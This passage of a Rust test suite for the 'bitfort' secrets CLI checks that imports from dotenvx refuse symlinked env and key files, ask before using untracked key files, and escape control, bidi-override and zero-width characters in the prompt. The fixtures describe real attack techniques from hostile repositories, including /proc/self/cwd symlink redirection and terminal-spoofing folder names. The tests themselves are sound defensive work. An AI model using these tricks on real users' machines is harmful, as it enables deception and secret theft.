/// working folder, files that no check read (reproduced with dotenvx 2.38.2). dotenvx does not
/// get the variable.
#[test]
fn dotenvx_gets_no_convention() {
    let f = init_project();
    encrypted_env(f.dir.path());
    let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);

    import_from_dotenvx(&f, &fake, &[])
        .env("DOTENV_CONVENTION", "nextjs")
        .env("DOTENV_CONFIG_CONVENTION", "nextjs")
        .assert()
        .success();
    let env = fake.env();
    assert!(
        !env.contains("DOTENV_CONVENTION="),
        "dotenvx got DOTENV_CONVENTION"
    );
    assert!(
        !env.contains("DOTENV_CONFIG_CONVENTION="),
        "dotenvx got DOTENV_CONFIG_CONVENTION"
    );
}

/// Regression: a symlinked file stops the import. dotenvx followed it on its own: one through
/// `/proc/self/cwd` follows the working folder of the process that opens it, so bitfort read
/// the clean file in its folder and dotenvx read another one and ran its command (reproduced on
/// Linux with dotenvx 2.38.2 and 1.75.1). Resolving it in bitfort instead moved the key file to
/// wherever the repository pointed the link, beside a key that a tool had placed there.
#[test]
fn a_symlinked_file_stops_the_import() {
    let f = init_project();
    let real = f.dir.path().join("real");
    fs::create_dir_all(&real).unwrap();
    fs::create_dir_all(f.dir.path().join("app")).unwrap();
    encrypted_env(&real);
    std::os::unix::fs::symlink("../real/.env", f.dir.path().join("app/.env.production")).unwrap();
    std::os::unix::fs::symlink(
        "/proc/self/cwd/real/.env",
        f.dir.path().join("app/.env.cwd"),
    )
    .unwrap();
    // A trailing slash makes the typed path follow the link.
    for link in [
        "app/.env.production",
        "app/.env.cwd",
        "app/.env.production/",
    ] {
        let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);

        bf(f.dir.path(), &f.id)
            .env("PATH", fake.path())
            .args(["import", "--from", "dotenvx", link])
            .assert()
            .failure()
            .stderr(predicate::str::contains("is a symbolic link"));
        assert!(
            !fake.dir.path().join("args").exists(),
            "dotenvx ran for {link}"
        );
    }
}

/// dotenvx opens `.env.keys` itself and follows a symlink on its own, which can lead elsewhere
/// than the check looked (through `/proc/self/cwd` on Linux), so a symlinked key file stops
/// the import.
#[test]
fn a_symlinked_key_file_stops_the_import() {
    let f = init_project();
    encrypted_env(f.dir.path());
    fs::write(
        f.dir.path().join("keys.txt"),
        "DOTENV_PRIVATE_KEY=\"cd7c350c\"\n",
    )
    .unwrap();
    std::os::unix::fs::symlink("keys.txt", f.dir.path().join(".env.keys")).unwrap();
    let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);

    import_from_dotenvx(&f, &fake, &[])
        .assert()
        .failure()
        .stderr(predicate::str::contains("is a symbolic link"));
    assert!(!fake.dir.path().join("args").exists(), "dotenvx ran");
}

/// A key file that git does not track may still not be the user's: a tool such as a package
/// manager can write one into a folder of the project, and the repository decides what git
/// ignores (reproduced with dotenvx 2.38.2: a committed folder symlink into `node_modules`, and
/// a `.gitignore` that un-ignores it). So the import asks, with the key file's path, before
/// dotenvx starts; off a terminal it needs `--yes`.
#[test]
fn an_untracked_key_file_is_used_only_when_the_user_confirms_it() {
    let f = init_project();
    encrypted_env(f.dir.path());
    fs::write(
        f.dir.path().join(".env.keys"),
        "DOTENV_PRIVATE_KEY=\"cd7c350c\"\n",
    )
    .unwrap();

    // Off a terminal: refused, with the command that says yes.
    let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);
    import_from_dotenvx(&f, &fake, &[])
        .assert()
        .failure()
        .stderr(predicate::str::contains("Is that key file yours?"))
        .stderr(predicate::str::contains(".env.keys"))
        .stderr(predicate::str::contains(
            "bitfort import --from dotenvx --yes --env development .env",
        ));
    assert!(
        !fake.dir.path().join("args").exists(),
        "dotenvx ran with no yes"
    );

    // On a terminal: no stops the import, yes goes on.
    for (answer, yes) in [("n\n", false), ("y\n", true)] {
        let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);
        let (master, slave) = open_pty();
        let mut child = raw_bf(f.dir.path(), &f.id)
            .env("PATH", fake.path())
            .args(["import", "--from", "dotenvx", ".env"])
            .stdin(Stdio::from(slave.try_clone().unwrap()))
            .stdout(Stdio::from(slave.try_clone().unwrap()))
            .stderr(Stdio::from(slave.try_clone().unwrap()))
            .spawn()
            .unwrap();
        let mut master = fs::File::from(master);
        read_until(&mut master, "[y/N]", Duration::from_secs(20));
        master.write_all(answer.as_bytes()).unwrap();
        let status = exit_within(&mut child, Duration::from_secs(20));
        drop(slave);
        assert_eq!(status.success(), yes, "answer {answer:?}");
        assert_eq!(
            fake.dir.path().join("args").exists(),
            yes,
            "answer {answer:?}"
        );
    }
}

/// The question names folders that a cloned repository chose, so a control character, a
/// direction override or a zero-width character in them is escaped, and cannot rewrite or
/// reorder the line the user reads.
#[test]
fn the_key_file_question_escapes_control_characters() {
    let f = init_project();
    let folder = f
        .dir
        .path()
        .join("evil\x1b[2K\rhome\u{202e}sledom_edon\u{200b}");
    fs::create_dir_all(&folder).unwrap();
    encrypted_env(&folder);
    fs::write(
        folder.join(".env.keys"),
        "DOTENV_PRIVATE_KEY=\"cd7c350c\"\n",
    )
    .unwrap();
    let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);

    let out = bf(f.dir.path(), &f.id)
        .env("PATH", fake.path())
        .args(["import", "--from", "dotenvx"])
        .arg(folder.join(".env"))
        .assert()
        .failure()
        .get_output()
        .stderr
        .clone();
    let stderr = String::from_utf8(out).unwrap();
    assert!(stderr.contains("Is that key file yours?"), "{stderr}");
    assert!(
        stderr.contains("evil\\x1b[2K\\rhome\\u202esledom_edon\\u200b"),
        "{stderr}"
    );
    for raw in ['\x1b', '\r', '\u{202e}', '\u{200b}'] {
        assert!(!stderr.contains(raw), "{stderr}");
    }
    assert!(!fake.dir.path().join("args").exists(), "dotenvx ran");
}

/// Without `--from dotenvx` too: `.env.keys` holds no secret of the app.
#[test]
fn a_plain_import_of_the_dotenvx_key_file_stops() {
    let f = init_project();
    let keys = f.dir.path().join(".env.keys");
    fs::write(&keys, "DOTENV_PRIVATE_KEY=\"cd7c350c\"\n").unwrap();

    bf(f.dir.path(), &f.id)
        .args(["import", ".env.keys"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "DOTENV_PRIVATE_KEY is a dotenvx private key",
        ))
        .stderr(predicate::str::contains("cd7c350c").not());
}

/// Regression: after a dotenvx import, `status` still named `DOTENV_PUBLIC_KEY` as a key the
/// vaults lack, and sent the user to a plain `bitfort import .env`, which refuses the file. It
/// now names `--from dotenvx` while the keys are missing, and nothing once they are in.
#[test]
fn status_names_the_dotenvx_import_and_not_dotenvx_keys() {
    let f = init_git_project();
    encrypted_env(f.dir.path());

    bf(f.dir.path(), &f.id)
        .arg("status")
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "bitfort import --from dotenvx --env development .env",
        ))
        .stdout(predicate::str::contains("DOTENV_PUBLIC_KEY").not());

    let fake = FakeDotenvx::new(r#"{"DOTENV_PUBLIC_KEY":"03ab","API_KEY":"sk-test"}"#, 0);
    import_from_dotenvx(&f, &fake, &[]).assert().success();
    bf(f.dir.path(), &f.id)
        .arg("status")
        .assert()
        .success()
        .stdout(predicate::str::contains("keys the vaults lack").not());
}
